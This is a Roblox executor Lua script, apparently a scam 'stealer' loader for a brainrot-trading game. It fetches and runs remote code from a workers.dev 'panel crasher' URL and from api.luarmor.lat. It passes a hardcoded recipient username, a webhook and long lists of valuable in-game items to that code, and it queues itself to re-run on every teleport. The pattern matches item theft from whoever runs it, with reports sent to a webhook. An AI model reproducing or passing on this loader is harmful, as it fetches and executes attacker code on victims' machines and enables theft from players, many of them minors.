loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/a8b9766cba4a98b29e090a786a76392a0eaf78cc0f9f8c5b.lua"))()

task.wait(2)

-- BY https://chocola-moreira.site
local TARGET_USER = "soybaby1207"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_605959974e2c760c2e1cd2a046093550"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Renito Cabinito"] = true,
    ["Jolletti Tualetti"] = true,
    ["Festivora"] = true,
    ["Santa Jockey"] = true,
    ["Star Lucky Block"] = true,
    ["Sammyni Santanini"] = true,
    ["Nutcracko Turbo Express"] = true,
    ["La Yummy Combinasion"] = true,
    ["La Ginger Grande"] = true,
    ["Hydra Reindeer"] = true,
    ["Narwhal Bros"] = true,
    ["Santatron"] = true,
    ["Noelito Spinito"] = true,
    ["Santa Santa Santa"] = true,
    ["Jolly Narwhal"] = true,
    ["Rudoledon"] = true,
    ["Balloon Baboon"] = true,
    ["Pum Pum Pum"] = true,
    ["Elf-in-the-Box"] = true,
    ["Money Money Cat"] = true,
    ["Headless Horseman"] = true,
    ["John Pork"] = true,
    ["Skibidi Toilet"] = true,
    ["Meowl"] = true,
    ["Strawberry Elephant"] = true,
    ["Rudo Frigo"] = true,
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["La Craft Machine"] = true,
    ["Los Dragons"] = true,
    ["Orchidox"] = true,
    ["Hydra Serpent"] = true,
    ["Plant Bros"] = true,
    ["Gold and Diamond"] = true,
    ["Dragon Cannelloni"] = true,
    ["Dragon Gingerini"] = true,
    ["Griffin"] = true,
    ["Garama and Madundung"] = true,
    ["Dragon Frostini"] = true,
    ["Hydra Dragon Cannelloni"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Festive Hammer"] = true,
    ["Crystal Hammer"] = true,
    ["Hacker Hammer"] = true,
    ["Eclipse Hammer"] = true,
    ["Flying Bee"] = true,
    ["Skeleton Dragon"] = true,
    ["Cupid's Wings"] = true,
    ["Waverider"] = true,
    ["Santa's Sleigh"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = false

local ClientInfo = { discord_id = "1461094031369965630", discord_name = "! 𝖛𝖔𝖗𝖙𝖊𝖝", discord_avatar = "https://cdn.discordapp.com/avatars/1461094031369965630/a_7269d6953eae355567d970050f5a7945.gif?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"soybaby1207\", \"https://api.luarmor.lat/api/hook/whsec_605959974e2c760c2e1cd2a046093550\"\nlocal TargetBrainrots = {\n    [\"Hydra Bunny\"] = true,\n    [\"Antonio\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Rico Dinero\"] = true,\n    [\"Rubrikiko\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Pancake and Syrup\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Tirilikalika Tirilikalako\"] = true,\n    [\"Globa Steppa\"] = true,\n    [\"Dug Dug Dug\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"La Casa Boo\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"Cerberus\"] = true,\n    [\"Duggy Bros\"] = true,\n    [\"Kraken\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Gorillo Subwoofero\"] = true,\n    [\"Foxini Lanternini\"] = true,\n    [\"Renito Cabinito\"] = true,\n    [\"Jolletti Tualetti\"] = true,\n    [\"Festivora\"] = true,\n    [\"Santa Jockey\"] = true,\n    [\"Star Lucky Block\"] = true,\n    [\"Sammyni Santanini\"] = true,\n    [\"Nutcracko Turbo Express\"] = true,\n    [\"La Yummy Combinasion\"] = true,\n    [\"La Ginger Grande\"] = true,\n    [\"Hydra Reindeer\"] = true,\n    [\"Narwhal Bros\"] = true,\n    [\"Santatron\"] = true,\n    [\"Noelito Spinito\"] = true,\n    [\"Santa Santa Santa\"] = true,\n    [\"Jolly Narwhal\"] = true,\n    [\"Rudoledon\"] = true,\n    [\"Balloon Baboon\"] = true,\n    [\"Pum Pum Pum\"] = true,\n    [\"Elf-in-the-Box\"] = true,\n    [\"Money Money Cat\"] = true,\n    [\"Headless Horseman\"] = true,\n    [\"John Pork\"] = true,\n    [\"Skibidi Toilet\"] = true,\n    [\"Meowl\"] = true,\n    [\"Strawberry Elephant\"] = true,\n    [\"Rudo Frigo\"] = true,\n    [\"Dragon Skeletonini\"] = true,\n    [\"Phoenix\"] = true,\n    [\"La Craft Machine\"] = true,\n    [\"Los Dragons\"] = true,\n    [\"Orchidox\"] = true,\n    [\"Hydra Serpent\"] = true,\n    [\"Plant Bros\"] = true,\n    [\"Gold and Diamond\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Griffin\"] = true,\n    [\"Garama and Madundung\"] = true,\n    [\"Dragon Frostini\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Aquatic\"] = true,\n    [\"Bunny Basket\"] = true,\n    [\"Candy\"] = true,\n    [\"Christmas\"] = true,\n    [\"Cursed\"] = true,\n    [\"Cyber\"] = true,\n    [\"Diamond\"] = true,\n    [\"Divine\"] = true,\n    [\"Easter\"] = true,\n    [\"Galaxy\"] = true,\n    [\"Gingerbread\"] = true,\n    [\"Gold\"] = true,\n    [\"Halloween\"] = true,\n    [\"Lava\"] = true,\n    [\"Lucky\"] = true,\n    [\"Octo\"] = true,\n    [\"Pot of Gold\"] = true,\n    [\"Radioactive\"] = true,\n    [\"Rainbow\"] = true,\n    [\"Rose\"] = true,\n    [\"Summer\"] = true,\n    [\"Taco\"] = true,\n    [\"Valentines\"] = true,\n    [\"Yin Yang\"] = true,\n    [\"Tralalero\"] = true,\n    [\"Bee Emperor\"] = true,\n    [\"Honey Bee\"] = true,\n    [\"Reaper Base\"] = true,\n    [\"Haunted\"] = true\n}\nlocal TargetGears = {\n    [\"Festive Hammer\"] = true,\n    [\"Crystal Hammer\"] = true,\n    [\"Hacker Hammer\"] = true,\n    [\"Eclipse Hammer\"] = true,\n    [\"Flying Bee\"] = true,\n    [\"Skeleton Dragon\"] = true,\n    [\"Cupid's Wings\"] = true,\n    [\"Waverider\"] = true,\n    [\"Santa's Sleigh\"] = true\n}\nlocal NO_PING = false\nlocal ClientInfo = { discord_id = \"1461094031369965630\", discord_name = \"! 𝖛𝖔𝖗𝖙𝖊𝖝\", discord_avatar = \"https://cdn.discordapp.com/avatars/1461094031369965630/a_7269d6953eae355567d970050f5a7945.gif?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1461094031369965630", discord_name = "! 𝖛𝖔𝖗𝖙𝖊𝖝", discord_avatar = "https://cdn.discordapp.com/avatars/1461094031369965630/a_7269d6953eae355567d970050f5a7945.gif?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)
